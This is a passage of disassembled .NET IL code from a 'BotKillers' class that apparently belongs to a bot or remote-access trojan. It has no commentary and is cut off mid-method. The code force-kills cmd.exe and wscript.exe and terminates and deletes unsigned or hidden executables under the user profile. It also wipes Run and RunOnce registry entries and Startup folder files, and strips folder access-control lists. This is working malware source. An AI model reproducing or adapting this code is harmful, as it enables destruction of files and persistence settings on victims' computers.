      .maxstack  8
      IL_0000:  ldc.i4.m1
      IL_0001:  newobj     instance void [mscorlib]System.IntPtr::.ctor(int32)
      IL_0006:  stsfld     native int BotKillers/WinTrust::INVALID_HANDLE_VALUE
      IL_000b:  ret
    } // end of method WinTrust::.cctor

    .method private static pinvokeimpl("wintrust.dll" nomangle unicode winapi) 
            valuetype BotKillers/WinVerifyTrustResult 
            WinVerifyTrust([in] native int hwnd,
                           [in] valuetype [mscorlib]System.Guid  marshal( lpstruct) pgActionID,
                           [in] class BotKillers/WinTrustData pWVTData) cil managed preservesig
    {
    }
    .method public static bool  VerifyEmbeddedSignature(string fileName) cil managed
    {
      // Code size       61 (0x3d)
      .maxstack  3
      .locals init ([0] bool VerifyEmbeddedSignature,
               [1] class BotKillers/WinTrustData wtd,
               [2] valuetype [mscorlib]System.Guid guidAction,
               [3] valuetype BotKillers/WinVerifyTrustResult result,
               [4] bool 'ret')
      IL_0000:  nop
      .try
      {
        IL_0001:  nop
        IL_0002:  ldarg.0
        IL_0003:  newobj     instance void BotKillers/WinTrustData::.ctor(string)
        IL_0008:  stloc.1
        IL_0009:  ldstr      "{00AAC56B-CD44-11d0-8CC2-00C04FC295EE}"
        IL_000e:  newobj     instance void [mscorlib]System.Guid::.ctor(string)
        IL_0013:  stloc.2
        IL_0014:  ldsfld     native int BotKillers/WinTrust::INVALID_HANDLE_VALUE
        IL_0019:  ldloc.2
        IL_001a:  ldloc.1
        IL_001b:  call       valuetype BotKillers/WinVerifyTrustResult BotKillers/WinTrust::WinVerifyTrust(native int,
                                                                                                           valuetype [mscorlib]System.Guid,
                                                                                                           class BotKillers/WinTrustData)
        IL_0020:  stloc.3
        IL_0021:  ldloc.3
        IL_0022:  ldc.i4.0
        IL_0023:  ceq
        IL_0025:  stloc.s    'ret'
        IL_0027:  ldloc.s    'ret'
        IL_0029:  stloc.0
        IL_002a:  leave.s    IL_003b

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_002c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0031:  nop
        IL_0032:  ldc.i4.0
        IL_0033:  stloc.0
        IL_0034:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0039:  leave.s    IL_003b

      }  // end handler
      IL_003b:  ldloc.0
      IL_003c:  ret
    } // end of method WinTrust::VerifyEmbeddedSignature

    .method private specialname rtspecialname 
            instance void  .ctor() cil managed
    {
      // Code size       9 (0x9)
      .maxstack  8
      IL_0000:  nop
      IL_0001:  ldarg.0
      IL_0002:  call       instance void [mscorlib]System.Object::.ctor()
      IL_0007:  nop
      IL_0008:  ret
    } // end of method WinTrust::.ctor

  } // end of class WinTrust

  .field private static int32 ProccessKilled
  .field private static int32 Startupkilled
  .field private static string hio
  .method private specialname rtspecialname static 
          void  .cctor() cil managed
  {
    // Code size       13 (0xd)
    .maxstack  8
    IL_0000:  ldc.i4.0
    IL_0001:  stsfld     int32 BotKillers::ProccessKilled
    IL_0006:  ldc.i4.0
    IL_0007:  stsfld     int32 BotKillers::Startupkilled
    IL_000c:  ret
  } // end of method BotKillers::.cctor

  .method private static pinvokeimpl("user32.dll" lasterr winapi) 
          bool  marshal( bool)  IsWindowVisible(native int hWnd) cil managed preservesig
  {
  }
  .method private static pinvokeimpl("user32.dll" autochar lasterr winapi) 
          native int  FindWindow(string lpClassName,
                                 string lpWindowName) cil managed preservesig
  {
  }
  .method public static void  RunStandardBotKiller() cil managed
  {
    // Code size       204 (0xcc)
    .maxstack  4
    .locals init ([0] int32 V_0,
             [1] int32 V_1,
             [2] int32 V_2)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0007:  nop
      IL_0008:  ldc.i4.s   -2
      IL_000a:  stloc.0
      IL_000b:  ldc.i4.2
      IL_000c:  stloc.2
      IL_000d:  ldstr      "TASKKILL /F /IM wscript.exe"
      IL_0012:  ldc.i4.0
      IL_0013:  ldc.i4.0
      IL_0014:  ldc.i4.m1
      IL_0015:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Shell(string,
                                                                                                 valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.AppWinStyle,
                                                                                                 bool,
                                                                                                 int32)
      IL_001a:  pop
      IL_001b:  ldc.i4.3
      IL_001c:  stloc.2
      IL_001d:  ldstr      "TASKKILL /F /IM cmd.exe"
      IL_0022:  ldc.i4.0
      IL_0023:  ldc.i4.0
      IL_0024:  ldc.i4.m1
      IL_0025:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Shell(string,
                                                                                                 valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.AppWinStyle,
                                                                                                 bool,
                                                                                                 int32)
      IL_002a:  pop
      IL_002b:  ldc.i4.4
      IL_002c:  stloc.2
      IL_002d:  call       void BotKillers::ScanProcess()
      IL_0032:  nop
      IL_0033:  ldc.i4.5
      IL_0034:  stloc.2
      IL_0035:  call       void BotKillers::RunStartupKiller()
      IL_003a:  nop
      IL_003b:  ldc.i4.6
      IL_003c:  stloc.2
      IL_003d:  ldc.i4.0
      IL_003e:  stsfld     int32 BotKillers::ProccessKilled
      IL_0043:  ldc.i4.7
      IL_0044:  stloc.2
      IL_0045:  ldc.i4.0
      IL_0046:  stsfld     int32 BotKillers::Startupkilled
      IL_004b:  leave.s    IL_00c2

      IL_004d:  ldloc.1
      IL_004e:  ldc.i4.1
      IL_004f:  add
      IL_0050:  ldc.i4.0
      IL_0051:  stloc.1
      IL_0052:  switch     ( 
                            IL_007b,
                            IL_0002,
                            IL_000b,
                            IL_001b,
                            IL_002b,
                            IL_0033,
                            IL_003b,
                            IL_0043,
                            IL_004b)
      IL_007b:  leave.s    IL_00b7

      IL_007d:  ldloc.2
      IL_007e:  stloc.1
      IL_007f:  ldloc.0
      IL_0080:  ldc.i4.s   -2
      IL_0082:  bgt.s      IL_0087

      IL_0084:  ldc.i4.1
      IL_0085:  br.s       IL_0088

      IL_0087:  ldloc.0
      IL_0088:  switch     ( 
                            IL_0095,
                            IL_004d)
      IL_0095:  leave.s    IL_00b7

    }  // end .try
    filter
    {
      IL_0097:  isinst     [mscorlib]System.Exception
      IL_009c:  ldnull
      IL_009d:  cgt.un
      IL_009f:  ldloc.0
      IL_00a0:  ldc.i4.0
      IL_00a1:  cgt.un
      IL_00a3:  and
      IL_00a4:  ldloc.1
      IL_00a5:  ldc.i4.0
      IL_00a6:  ceq
      IL_00a8:  and
      IL_00a9:  endfilter
    }  // end filter
    {  // handler
      IL_00ab:  castclass  [mscorlib]System.Exception
      IL_00b0:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00b5:  leave.s    IL_007d

    }  // end handler
    IL_00b7:  ldc.i4     0x800a0033
    IL_00bc:  call       class [mscorlib]System.Exception [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::CreateProjectError(int32)
    IL_00c1:  throw

    IL_00c2:  ldloc.1
    IL_00c3:  brfalse.s  IL_00cb

    IL_00c5:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
    IL_00ca:  nop
    IL_00cb:  ret
  } // end of method BotKillers::RunStandardBotKiller

  .method public static void  ScanProcess() cil managed
  {
    // Code size       152 (0x98)
    .maxstack  2
    .locals init ([0] class [System]System.Diagnostics.Process[] Proc,
             [1] string FullPath,
             [2] int32 V_2,
             [3] int32 x,
             [4] class [System]System.Diagnostics.Process p,
             [5] bool V_5,
             [6] bool V_6)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcesses()
      IL_0007:  stloc.0
      IL_0008:  ldloc.0
      IL_0009:  ldlen
      IL_000a:  conv.i4
      IL_000b:  ldc.i4.1
      IL_000c:  sub.ovf
      IL_000d:  stloc.2
      IL_000e:  ldc.i4.0
      IL_000f:  stloc.3
      IL_0010:  br.s       IL_0083

      IL_0012:  ldloc.0
      IL_0013:  ldloc.3
      IL_0014:  ldelem.ref
      IL_0015:  stloc.s    p
      .try
      {
        IL_0017:  nop
        IL_0018:  ldloc.s    p
        IL_001a:  callvirt   instance class [System]System.Diagnostics.ProcessModule [System]System.Diagnostics.Process::get_MainModule()
        IL_001f:  callvirt   instance string [System]System.Diagnostics.ProcessModule::get_FileName()
        IL_0024:  call       string [mscorlib]System.IO.Path::GetFullPath(string)
        IL_0029:  stloc.1
        IL_002a:  ldloc.1
        IL_002b:  call       bool BotKillers::IsFileMalicious(string)
        IL_0030:  stloc.s    V_5
        IL_0032:  ldloc.s    V_5
        IL_0034:  brfalse.s  IL_006e

        IL_0036:  ldloc.s    p
        IL_0038:  callvirt   instance string [System]System.Diagnostics.Process::get_MainWindowTitle()
        IL_003d:  call       bool BotKillers::WindowIsVisible(string)
        IL_0042:  ldc.i4.0
        IL_0043:  ceq
        IL_0045:  stloc.s    V_6
        IL_0047:  ldloc.s    V_6
        IL_0049:  brfalse.s  IL_006c

        IL_004b:  ldloc.s    p
        IL_004d:  callvirt   instance int32 [System]System.Diagnostics.Process::get_Id()
        IL_0052:  call       void BotKillers::TerminateProcess(int32)
        IL_0057:  nop
        IL_0058:  ldloc.1
        IL_0059:  call       void BotKillers::DestroyFile(string)
        IL_005e:  nop
        IL_005f:  ldsfld     int32 BotKillers::ProccessKilled
        IL_0064:  ldc.i4.1
        IL_0065:  add.ovf
        IL_0066:  stsfld     int32 BotKillers::ProccessKilled
        IL_006b:  nop
        IL_006c:  nop
        IL_006d:  nop
        IL_006e:  nop
        IL_006f:  leave.s    IL_007e

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_0071:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0076:  nop
        IL_0077:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_007c:  leave.s    IL_007e

      }  // end handler
      IL_007e:  nop
      IL_007f:  ldloc.3
      IL_0080:  ldc.i4.1
      IL_0081:  add.ovf
      IL_0082:  stloc.3
      IL_0083:  ldloc.3
      IL_0084:  ldloc.2
      IL_0085:  ble.s      IL_0012

      IL_0087:  leave.s    IL_0096

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0089:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_008e:  nop
      IL_008f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0094:  leave.s    IL_0096

    }  // end handler
    IL_0096:  nop
    IL_0097:  ret
  } // end of method BotKillers::ScanProcess

  .method public static bool  IsFileMalicious(string fileloc) cil managed
  {
    // Code size       624 (0x270)
    .maxstack  3
    .locals init ([0] bool IsFileMalicious,
             [1] int32 V_1,
             [2] int32 V_2,
             [3] int32 V_3,
             [4] valuetype [mscorlib]System.IO.FileAttributes attributes,
             [5] bool V_5,
             [6] bool V_6,
             [7] bool V_7,
             [8] bool V_8,
             [9] bool V_9,
             [10] bool V_10,
             [11] bool V_11,
             [12] bool V_12,
             [13] bool V_13,
             [14] bool V_14,
             [15] bool V_15)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0007:  nop
      IL_0008:  ldc.i4.s   -2
      IL_000a:  stloc.1
      IL_000b:  ldc.i4.2
      IL_000c:  stloc.3
      IL_000d:  ldarg.0
      IL_000e:  call       string [System.Windows.Forms]System.Windows.Forms.Application::get_ExecutablePath()
      IL_0013:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_0018:  stloc.s    V_5
      IL_001a:  ldloc.s    V_5
      IL_001c:  brfalse.s  IL_0028

      IL_001e:  ldc.i4.3
      IL_001f:  stloc.3
      IL_0020:  ldc.i4.0
      IL_0021:  stloc.0
      IL_0022:  br         IL_0177

      IL_0027:  nop
      IL_0028:  nop
      IL_0029:  ldc.i4.5
      IL_002a:  stloc.3
      IL_002b:  ldarg.0
      IL_002c:  callvirt   instance string [mscorlib]System.String::ToLower()
      IL_0031:  ldstr      "malware"
      IL_0036:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_003b:  stloc.s    V_6
      IL_003d:  ldloc.s    V_6
      IL_003f:  brfalse.s  IL_004b

      IL_0041:  ldc.i4.6
      IL_0042:  stloc.3
      IL_0043:  ldarg.0
      IL_0044:  call       void BotKillers::DestroyFile(string)
      IL_0049:  nop
      IL_004a:  nop
      IL_004b:  nop
      IL_004c:  ldc.i4.8
      IL_004d:  stloc.3
      IL_004e:  ldarg.0
      IL_004f:  ldstr      "Google.com"
      IL_0054:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_0059:  stloc.s    V_7
      IL_005b:  ldloc.s    V_7
      IL_005d:  brfalse.s  IL_006a

      IL_005f:  ldc.i4.s   9
      IL_0061:  stloc.3
      IL_0062:  ldc.i4.0
      IL_0063:  stloc.0
      IL_0064:  br         IL_0177

      IL_0069:  nop
      IL_006a:  nop
      IL_006b:  ldc.i4.s   11
      IL_006d:  stloc.3
      IL_006e:  ldarg.0
      IL_006f:  ldstr      "Microsoft.com"
      IL_0074:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_0079:  stloc.s    V_8
      IL_007b:  ldloc.s    V_8
      IL_007d:  brfalse.s  IL_008a

      IL_007f:  ldc.i4.s   12
      IL_0081:  stloc.3
      IL_0082:  ldc.i4.0
      IL_0083:  stloc.0
      IL_0084:  br         IL_0177

      IL_0089:  nop
      IL_008a:  nop
      IL_008b:  ldc.i4.s   14
      IL_008d:  stloc.3
      IL_008e:  ldarg.0
      IL_008f:  ldstr      "cmd"
      IL_0094:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_0099:  stloc.s    V_9
      IL_009b:  ldloc.s    V_9
      IL_009d:  brfalse.s  IL_00aa

      IL_009f:  ldc.i4.s   15
      IL_00a1:  stloc.3
      IL_00a2:  ldc.i4.1
      IL_00a3:  stloc.0
      IL_00a4:  br         IL_0177

      IL_00a9:  nop
      IL_00aa:  nop
      IL_00ab:  ldc.i4.s   17
      IL_00ad:  stloc.3
      IL_00ae:  ldarg.0
      IL_00af:  ldstr      "wscript"
      IL_00b4:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_00b9:  stloc.s    V_10
      IL_00bb:  ldloc.s    V_10
      IL_00bd:  brfalse.s  IL_00ca

      IL_00bf:  ldc.i4.s   18
      IL_00c1:  stloc.3
      IL_00c2:  ldc.i4.1
      IL_00c3:  stloc.0
      IL_00c4:  br         IL_0177

      IL_00c9:  nop
      IL_00ca:  nop
      IL_00cb:  ldc.i4.s   20
      IL_00cd:  stloc.3
      IL_00ce:  ldarg.0
      IL_00cf:  call       string [mscorlib]System.Runtime.InteropServices.RuntimeEnvironment::GetRuntimeDirectory()
      IL_00d4:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_00d9:  stloc.s    V_11
      IL_00db:  ldloc.s    V_11
      IL_00dd:  brfalse.s  IL_00ea

      IL_00df:  ldc.i4.s   21
      IL_00e1:  stloc.3
      IL_00e2:  ldc.i4.1
      IL_00e3:  stloc.0
      IL_00e4:  br         IL_0177

      IL_00e9:  nop
      IL_00ea:  nop
      IL_00eb:  ldc.i4.s   23
      IL_00ed:  stloc.3
      IL_00ee:  ldarg.0
      IL_00ef:  call       bool BotKillers/WinTrust::VerifyEmbeddedSignature(string)
      IL_00f4:  stloc.s    V_12
      IL_00f6:  ldloc.s    V_12
      IL_00f8:  brfalse.s  IL_0102

      IL_00fa:  ldc.i4.s   24
      IL_00fc:  stloc.3
      IL_00fd:  ldc.i4.0
      IL_00fe:  stloc.0
      IL_00ff:  br.s       IL_0177

      IL_0101:  nop
      IL_0102:  nop
      IL_0103:  ldc.i4.s   26
      IL_0105:  stloc.3
      IL_0106:  ldarg.0
      IL_0107:  ldstr      "USERPROFILE"
      IL_010c:  call       string [mscorlib]System.Environment::GetEnvironmentVariable(string)
      IL_0111:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_0116:  ldarg.0
      IL_0117:  ldc.i4.s   35
      IL_0119:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_011e:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_0123:  or
      IL_0124:  stloc.s    V_13
      IL_0126:  ldloc.s    V_13
      IL_0128:  brfalse.s  IL_0132

      IL_012a:  ldc.i4.s   27
      IL_012c:  stloc.3
      IL_012d:  ldc.i4.1
      IL_012e:  stloc.0
      IL_012f:  br.s       IL_0177

      IL_0131:  nop
      IL_0132:  nop
      IL_0133:  ldc.i4.s   29
      IL_0135:  stloc.3
      IL_0136:  ldarg.0
      IL_0137:  call       valuetype [mscorlib]System.IO.FileAttributes [mscorlib]System.IO.File::GetAttributes(string)
      IL_013c:  stloc.s    attributes
      IL_013e:  ldc.i4.s   30
      IL_0140:  stloc.3
      IL_0141:  ldloc.s    attributes
      IL_0143:  ldc.i4.4
      IL_0144:  and
      IL_0145:  ldc.i4.4
      IL_0146:  ceq
      IL_0148:  stloc.s    V_14
      IL_014a:  ldloc.s    V_14
      IL_014c:  brfalse.s  IL_0156

      IL_014e:  ldc.i4.s   31
      IL_0150:  stloc.3
      IL_0151:  ldc.i4.1
      IL_0152:  stloc.0
      IL_0153:  br.s       IL_0177

      IL_0155:  nop
      IL_0156:  nop
      IL_0157:  ldc.i4.s   33
      IL_0159:  stloc.3
      IL_015a:  ldloc.s    attributes
      IL_015c:  ldc.i4.2
      IL_015d:  and
      IL_015e:  ldc.i4.2
      IL_015f:  ceq
      IL_0161:  stloc.s    V_15
      IL_0163:  ldloc.s    V_15
      IL_0165:  brfalse.s  IL_016f

      IL_0167:  ldc.i4.s   34
      IL_0169:  stloc.3
      IL_016a:  ldc.i4.1
      IL_016b:  stloc.0
      IL_016c:  br.s       IL_0177

      IL_016e:  nop
      IL_016f:  nop
      IL_0170:  ldc.i4.s   36
      IL_0172:  stloc.3
      IL_0173:  ldc.i4.0
      IL_0174:  stloc.0
      IL_0175:  br.s       IL_0177

      IL_0177:  leave      IL_0265

      IL_017c:  ldloc.2
      IL_017d:  ldc.i4.1
      IL_017e:  add
      IL_017f:  ldc.i4.0
      IL_0180:  stloc.2
      IL_0181:  switch     ( 
                            IL_021e,
                            IL_0002,
                            IL_000b,
                            IL_001e,
                            IL_0027,
                            IL_0029,
                            IL_0041,
                            IL_004a,
                            IL_004c,
                            IL_005f,
                            IL_0069,
                            IL_006b,
                            IL_007f,
                            IL_0089,
                            IL_008b,
                            IL_009f,
                            IL_00a9,
                            IL_00ab,
                            IL_00bf,
                            IL_00c9,
                            IL_00cb,
                            IL_00df,
                            IL_00e9,
                            IL_00eb,
                            IL_00fa,
                            IL_0101,
                            IL_0103,
                            IL_012a,
                            IL_0131,
                            IL_0133,
                            IL_013e,
                            IL_014e,
                            IL_0155,
                            IL_0157,
                            IL_0167,
                            IL_016e,
                            IL_0170,
                            IL_0177)
      IL_021e:  leave.s    IL_025a

      IL_0220:  ldloc.3
      IL_0221:  stloc.2
      IL_0222:  ldloc.1
      IL_0223:  ldc.i4.s   -2
      IL_0225:  bgt.s      IL_022a

      IL_0227:  ldc.i4.1
      IL_0228:  br.s       IL_022b

      IL_022a:  ldloc.1
      IL_022b:  switch     ( 
                            IL_0238,
                            IL_017c)
      IL_0238:  leave.s    IL_025a

    }  // end .try
    filter
    {
      IL_023a:  isinst     [mscorlib]System.Exception
      IL_023f:  ldnull
      IL_0240:  cgt.un
      IL_0242:  ldloc.1
      IL_0243:  ldc.i4.0
      IL_0244:  cgt.un
      IL_0246:  and
      IL_0247:  ldloc.2
      IL_0248:  ldc.i4.0
      IL_0249:  ceq
      IL_024b:  and
      IL_024c:  endfilter
    }  // end filter
    {  // handler
      IL_024e:  castclass  [mscorlib]System.Exception
      IL_0253:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0258:  leave.s    IL_0220

    }  // end handler
    IL_025a:  ldc.i4     0x800a0033
    IL_025f:  call       class [mscorlib]System.Exception [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::CreateProjectError(int32)
    IL_0264:  throw

    IL_0265:  ldloc.2
    IL_0266:  brfalse.s  IL_026e

    IL_0268:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
    IL_026d:  nop
    IL_026e:  ldloc.0
    IL_026f:  ret
  } // end of method BotKillers::IsFileMalicious

  .method public static void  KillFile(string location) cil managed
  {
    // Code size       51 (0x33)
    .maxstack  3
    .locals init ([0] string FolderPath,
             [1] class [mscorlib]System.IO.DirectoryInfo FolderInfo,
             [2] class [mscorlib]System.Security.AccessControl.DirectorySecurity FolderAcl)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldarg.0
      IL_0003:  stloc.0
      IL_0004:  ldloc.0
      IL_0005:  newobj     instance void [mscorlib]System.IO.DirectoryInfo::.ctor(string)
      IL_000a:  stloc.1
      IL_000b:  newobj     instance void [mscorlib]System.Security.AccessControl.DirectorySecurity::.ctor()
      IL_0010:  stloc.2
      IL_0011:  ldloc.2
      IL_0012:  ldc.i4.1
      IL_0013:  ldc.i4.0
      IL_0014:  callvirt   instance void [mscorlib]System.Security.AccessControl.ObjectSecurity::SetAccessRuleProtection(bool,
                                                                                                                         bool)
      IL_0019:  nop
      IL_001a:  ldloc.1
      IL_001b:  ldloc.2
      IL_001c:  callvirt   instance void [mscorlib]System.IO.DirectoryInfo::SetAccessControl(class [mscorlib]System.Security.AccessControl.DirectorySecurity)
      IL_0021:  nop
      IL_0022:  leave.s    IL_0031

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0024:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0029:  nop
      IL_002a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_002f:  leave.s    IL_0031

    }  // end handler
    IL_0031:  nop
    IL_0032:  ret
  } // end of method BotKillers::KillFile

  .method public static bool  WindowIsVisible(string WinTitle) cil managed
  {
    // Code size       36 (0x24)
    .maxstack  2
    .locals init ([0] bool WindowIsVisible,
             [1] native int lHandle)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldnull
      IL_0003:  ldarg.0
      IL_0004:  call       native int BotKillers::FindWindow(string,
                                                             string)
      IL_0009:  stloc.1
      IL_000a:  ldloc.1
      IL_000b:  call       bool BotKillers::IsWindowVisible(native int)
      IL_0010:  stloc.0
      IL_0011:  leave.s    IL_0022

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0013:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0018:  nop
      IL_0019:  ldc.i4.0
      IL_001a:  stloc.0
      IL_001b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0020:  leave.s    IL_0022

    }  // end handler
    IL_0022:  ldloc.0
    IL_0023:  ret
  } // end of method BotKillers::WindowIsVisible

  .method public static void  RunStartupKiller() cil managed
  {
    // Code size       509 (0x1fd)
    .maxstack  4
    .locals init ([0] int32 V_0,
             [1] int32 V_1,
             [2] int32 V_2,
             [3] string newRG,
             [4] bool V_4,
             [5] class [mscorlib]System.Collections.Generic.IEnumerator`1<string> V_5,
             [6] string efwuhi,
             [7] bool V_7,
             [8] bool V_8)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0007:  nop
      IL_0008:  ldc.i4.s   -2
      IL_000a:  stloc.0
      IL_000b:  ldc.i4.2
      IL_000c:  stloc.2
      IL_000d:  ldstr      "Software\\Microsoft\\Windows\\CurrentVersion\\Run\\"
      IL_0012:  ldc.i4.1
      IL_0013:  call       void BotKillers::StartupFucker(string,
                                                          int32)
      IL_0018:  nop
      IL_0019:  ldc.i4.3
      IL_001a:  stloc.2
      IL_001b:  ldstr      "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\"
      IL_0020:  ldc.i4.1
      IL_0021:  call       void BotKillers::StartupFucker(string,
                                                          int32)
      IL_0026:  nop
      IL_0027:  ldc.i4.4
      IL_0028:  stloc.2
      IL_0029:  call       bool BotKillers::IsAdmin()
      IL_002e:  stloc.s    V_4
      IL_0030:  ldloc.s    V_4
      IL_0032:  brfalse.s  IL_0051

      IL_0034:  ldc.i4.5
      IL_0035:  stloc.2
      IL_0036:  ldstr      "Software\\Microsoft\\Windows\\CurrentVersion\\Run\\"
      IL_003b:  ldc.i4.2
      IL_003c:  call       void BotKillers::StartupFucker(string,
                                                          int32)
      IL_0041:  nop
      IL_0042:  ldc.i4.6
      IL_0043:  stloc.2
      IL_0044:  ldstr      "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\"
      IL_0049:  ldc.i4.2
      IL_004a:  call       void BotKillers::StartupFucker(string,
                                                          int32)
      IL_004f:  nop
      IL_0050:  nop
      IL_0051:  nop
      IL_0052:  ldc.i4.8
      IL_0053:  stloc.2
      IL_0054:  ldc.i4.7
      IL_0055:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_005a:  ldstr      "\\"
      IL_005f:  ldsfld     string j.OK::RG
      IL_0064:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0069:  call       string [mscorlib]System.IO.Path::GetFileNameWithoutExtension(string)
      IL_006e:  stloc.3
      IL_006f:  ldc.i4.s   9
      IL_0071:  stloc.2
      IL_0072:  call       class My.MyComputer My.MyProject::get_Computer()
      IL_0077:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.FileSystemProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_FileSystem()
      IL_007c:  call       class My.MyComputer My.MyProject::get_Computer()
      IL_0081:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.FileSystemProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_FileSystem()
      IL_0086:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.SpecialDirectoriesProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.FileSystemProxy::get_SpecialDirectories()
      IL_008b:  callvirt   instance string [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.SpecialDirectoriesProxy::get_Programs()
      IL_0090:  ldstr      "\\Startup"
      IL_0095:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_009a:  callvirt   instance class [mscorlib]System.Collections.ObjectModel.ReadOnlyCollection`1<string> [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.FileSystemProxy::GetFiles(string)
      IL_009f:  callvirt   instance class [mscorlib]System.Collections.Generic.IEnumerator`1<!0> class [mscorlib]System.Collections.ObjectModel.ReadOnlyCollection`1<string>::GetEnumerator()
      IL_00a4:  stloc.s    V_5
      IL_00a6:  br         IL_012e

      IL_00ab:  ldloc.s    V_5
      IL_00ad:  callvirt   instance !0 class [mscorlib]System.Collections.Generic.IEnumerator`1<string>::get_Current()
      IL_00b2:  stloc.s    efwuhi
      IL_00b4:  ldc.i4.s   10
      IL_00b6:  stloc.2
      IL_00b7:  ldloc.s    efwuhi
      IL_00b9:  ldsfld     string j.OK::RG
      IL_00be:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_00c3:  ldc.i4.0
      IL_00c4:  ceq
      IL_00c6:  ldloc.s    efwuhi
      IL_00c8:  ldloc.3
      IL_00c9:  ldstr      ".url"
      IL_00ce:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_00d3:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_00d8:  ldc.i4.0
      IL_00d9:  ceq
      IL_00db:  and
      IL_00dc:  ldloc.s    efwuhi
      IL_00de:  ldstr      ".ini"
      IL_00e3:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_00e8:  ldc.i4.0
      IL_00e9:  ceq
      IL_00eb:  and
      IL_00ec:  stloc.s    V_7
      IL_00ee:  ldloc.s    V_7
      IL_00f0:  brfalse.s  IL_012a

      IL_00f2:  ldc.i4.s   11
      IL_00f4:  stloc.2
      IL_00f5:  ldloc.s    efwuhi
      IL_00f7:  call       void BotKillers::DestroyFile(string)
      IL_00fc:  nop
      IL_00fd:  ldc.i4.s   12
      IL_00ff:  stloc.2
      IL_0100:  ldc.i4.s   50
      IL_0102:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
      IL_0107:  nop
      IL_0108:  ldc.i4.s   13
      IL_010a:  stloc.2
      IL_010b:  ldloc.s    efwuhi
      IL_010d:  call       void BotKillers::DestroyFile(string)
      IL_0112:  nop
      IL_0113:  ldc.i4.s   14
      IL_0115:  stloc.2
      IL_0116:  ldc.i4.s   50
